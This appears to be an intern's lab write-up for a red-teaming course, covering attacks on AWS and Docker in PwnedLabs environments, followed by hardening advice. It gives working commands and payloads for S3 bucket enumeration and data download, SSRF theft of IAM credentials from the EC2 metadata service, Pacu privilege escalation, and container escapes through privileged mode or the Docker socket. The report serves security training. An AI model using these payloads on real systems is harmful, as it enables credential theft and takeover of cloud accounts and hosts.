# ☁️ Week 11 — Cloud Security & Attacking Modern Infrastructure

**Intern:** Ali Ahsan | **Roll No:** CSI-B1-427
**Program:** Cyberstar Cybersecurity Red Teaming Internship
**Instructor:** Umar Niaz
**Date:** 18 May 2026
**Target Environment:** AWS (PwnedLabs) · Docker

---

## 📌 Overview

The final week covered cloud and container security — from S3 bucket misconfiguration exploitation and SSRF-based credential theft, to IAM privilege escalation and Docker container escapes. The objective was to demonstrate how a single web vulnerability can lead to full cloud account takeover.

---

## 🧪 Tasks Covered

### Task 01 — Cloud Reconnaissance & S3 Bucket Leaks

**Tools used for bucket enumeration:**

| Tool | Purpose |
|------|---------|
| S3Scanner | Check bucket permissions without credentials |
| CloudEnum | Generate 1,837 naming mutations from keywords |
| GrayHatWarfare | Search indexed public cloud files |

```bash
# S3Scanner
python3 s3scanner.py dev.huge-logistics.com

# CloudEnum
python3 cloud_enum.py -k huge-logistics

# Manual verification
aws s3 ls s3://dev.huge-logistics.com/shared/ --no-sign-request
```

**Discovered:** Open bucket `huge-logistics-storage` with publicly listed backup archives.

**Data Harvested:**
```bash
aws s3 cp s3://dev.huge-logistics.com/shared/hl_migration_project.zip . --no-sign-request
cat migrate_secrets.ps1   # Hardcoded AWS credentials in plaintext found!
```

### Task 02 — SSRF to AWS Metadata Service (IMDS)

Server-Side Request Forgery used to query the internal IMDS endpoint `169.254.169.254` — only accessible from within the EC2 instance itself.

**Attack Chain:**

| Step | Payload | Result |
|------|---------|--------|
| 1 | `name=169.254.169.254/latest/meta-data` | IMDS directory listing |
| 2 | `name=.../iam/security-credentials/` | Attached IAM role name |
| 3 | `name=.../security-credentials/<ROLE>` | AccessKeyId, SecretAccessKey, Token |
| 4 | `aws configure` | Authenticated AWS CLI session |
| 5 | `aws sts get-caller-identity` | Compromised role confirmed |

### Task 03 — IAM Privilege Escalation (Pacu)

```bash
pacu
set_keys
run iam__enum_permissions
run iam__enum_users_roles_policies_groups
run iam__detect_honeytokens
```

**Dangerous permissions identified:**

| Permission | Escalation Path |
|-----------|----------------|
| `iam:CreateAccessKey` | Generate credentials for any IAM user |
| `iam:AttachUserPolicy` | Attach AdministratorAccess to self |
| `iam:PutUserPolicy` | Inject inline full-access policy |
| `iam:PassRole` | Pass privileged role to Lambda/EC2 |
| `sts:AssumeRole` | Assume more privileged role |

### Task 04 — Container & Kubernetes Security (Docker Escapes)

**Privileged Container Escape:**
```bash
# Start privileged container
docker run -it --privileged ubuntu bash

# Enumerate host block devices
lsblk

# Mount host filesystem and escape
mkdir /mnt/host && mount /dev/sda1 /mnt/host
chroot /mnt/host /bin/bash   # Full host OS access ✅
```

**Docker Socket Abuse:**
```bash
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host ubuntu chroot /host
```

**Escape Techniques Reference:**

| Technique | Prerequisite | Risk |
|-----------|-------------|------|
| Privileged Mode | `--privileged` flag | Full host OS access |
| Docker Socket | `/var/run/docker.sock` mounted | Full Docker daemon control |
| CDK Automated | CDK binary available | Auto-detects and escapes |

---

## 🛡️ Security Recommendations

**S3 Hardening:**
- Enable S3 Block Public Access at account level
- Never embed bucket names in client-side HTML/JS
- Never store credentials in S3 — use AWS Secrets Manager

**SSRF Mitigation:**
- Enforce IMDSv2 on all EC2 instances (`--http-tokens required`)
- Block outbound requests to 169.254.0.0/16 at the application layer

**Container Hardening:**
- Never run containers with `--privileged` flag in production
- Never mount `/var/run/docker.sock` inside containers
- Use `--cap-drop ALL`, `--read-only` filesystem as defaults
- Implement Seccomp profiles and AppArmor policies

---

## 🛠️ Tools Used

`S3Scanner` · `CloudEnum` · `GrayHatWarfare` · `AWS CLI` · `Pacu` · `Nmap` · `Docker` · `CDK`

---

## ⚠️ Disclaimer

> Performed using **PwnedLabs authorized lab environments** and isolated Docker VMs. For educational purposes only. Never test against real cloud infrastructure without explicit written authorization.
